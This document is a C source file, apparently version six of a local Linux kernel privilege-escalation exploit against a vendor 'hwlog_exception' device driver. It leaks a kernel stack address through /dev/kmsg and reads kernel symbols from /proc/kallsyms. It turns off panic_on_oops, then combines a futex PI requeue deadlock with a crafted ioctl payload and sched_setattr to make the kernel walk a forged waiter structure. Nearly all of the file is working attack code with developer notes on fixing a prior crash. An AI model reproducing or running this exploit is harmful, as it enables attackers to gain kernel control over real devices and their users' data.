/* v6: the task that blocks+ioctls must be the one whose stack we leaked.
 *
 * v5 crashed at the assertion (+0x4d8) with
 *     x28 (A) = leaked_stack + 0x3870          <- correct
 *     x27     = *(A+0x10) = garbage            <- wrong
 * because the carrier was written by a *pthread* (thread_T) while A pointed at
 * the MAIN thread's stack.  Two different kernel stacks.
 *
 * Fix: run everything on the MAIN thread of the child:
 *    main   : locks inner, waits park (REQUEUE_PI->target), 1s timeout,
 *             then ioctl(0xad01) -> carrier lands on MAIN's stack
 *    O      : locks target, then blocks taking inner
 *    parent : CMP_REQUEUE_PI(park->target) -> -EDEADLK
 *    W      : sched_setattr(main_tid, nice=19)  -> walk
 *
 * sched_setattr on another thread of the same process is allowed without
 * CAP_SYS_NICE as long as nice is *raised* (check_same_owner + no can_nice).
 * The walk then dereferences main's pi_blocked_on, which points into main's
 * stack, where our carrier is -> *(A+0x10) is ours.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_main_tid, g_main_blocked, g_owner_ready, g_done;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

/* O: own target, then block taking inner (owned by main). */
static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_owner_ready = 1;
    __sync_synchronize();
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* blocks */
    return NULL;
}

/* R: perform the CMP_REQUEUE_PI that triggers -EDEADLK on main's waiter. */
static void *thread_requeue(void *p)
{
    (void)p;
    while (!g_owner_ready) usleep(1000);
    usleep(120000);                       /* let main reach the futex */
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[v6] requeue -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);
    return NULL;
}

/* W: a separate PROCESS walks our main thread.  Same uid is enough for
 * check_same_owner(), and raising nice() needs no CAP_SYS_NICE. */
static void walk_from_child(pid_t target_tid, int delay_us)
{
    usleep(delay_us);
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    long r = syscall(__NR_sched_setattr, target_tid, &a, 0);
    printf("[v6] walker child: sched_setattr(%d) -> %ld errno=%d (%s)\n",
           target_tid, r, errno, strerror(errno));
    fflush(stdout);
    _exit(0);
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static void run_shape(uint64_t s1, unsigned long long init_task, unsigned long long pt)
{
    uint64_t A = s1 + BUF_BASE_OFF;
    uint64_t x27 = pt - 0x18;

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + 0x10) = x27;
    *(uint64_t *)(g_buf + 0x18) = init_task;
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;
    printf("[v6] A=%#llx x27=%#llx\n", (unsigned long long)A, (unsigned long long)x27);
    fflush(stdout);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    g_main_tid = (int)syscall(__NR_gettid);

    pthread_t o, rq;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&rq, NULL, thread_requeue, NULL);

    /* MAIN thread: take inner, then wait on park */
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    while (!g_owner_ready) usleep(1000);

    printf("[v6] main blocking on park (tid %d)\n", g_main_tid); fflush(stdout);
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    long r = futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    printf("[v6] main park wait -> %ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);

    /* carrier onto MAIN's stack, then let the walker go */
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    printf("[v6] carrier written by main, releasing walker\n"); fflush(stdout);
    g_done = 1;
    __sync_synchronize();

    /* spawn the walking process now that the carrier is on our stack */
    pid_t w = fork();
    if (w == 0) walk_from_child(g_main_tid, 150000);
    for (;;) pause();
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");

    if (argc > 1) {                       /* child mode */
        uint64_t s1 = strtoull(argv[1], NULL, 16);
        run_shape(s1, init_task, pt);
        _exit(0);
    }

    printf("[v6] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    fflush(stdout);

    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[v6] leaked stack = %#llx\n", (unsigned long long)s1);
    if (!s1) return 1;
    fflush(stdout);

    char hex[32];
    snprintf(hex, sizeof hex, "%llx", (unsigned long long)s1);
    pid_t c2 = fork();
    if (c2 == 0) { execl("/exploit", "exploit", hex, (char *)NULL); _exit(9); }

    int died = 0;
    for (int i = 0; i < 120; i++) {
        int s2 = 0;
        if (waitpid(c2, &s2, WNOHANG) == c2) { died = 1; st = s2; break; }
        usleep(100000);
    }
    printf("[v6] child %s", died ? "exited" : "alive after 12s\n");
    if (died) printf(" status=%#x sig=%d\n", st, WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    if (!died) kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    printf("[v6] done\n");
    return 0;
}
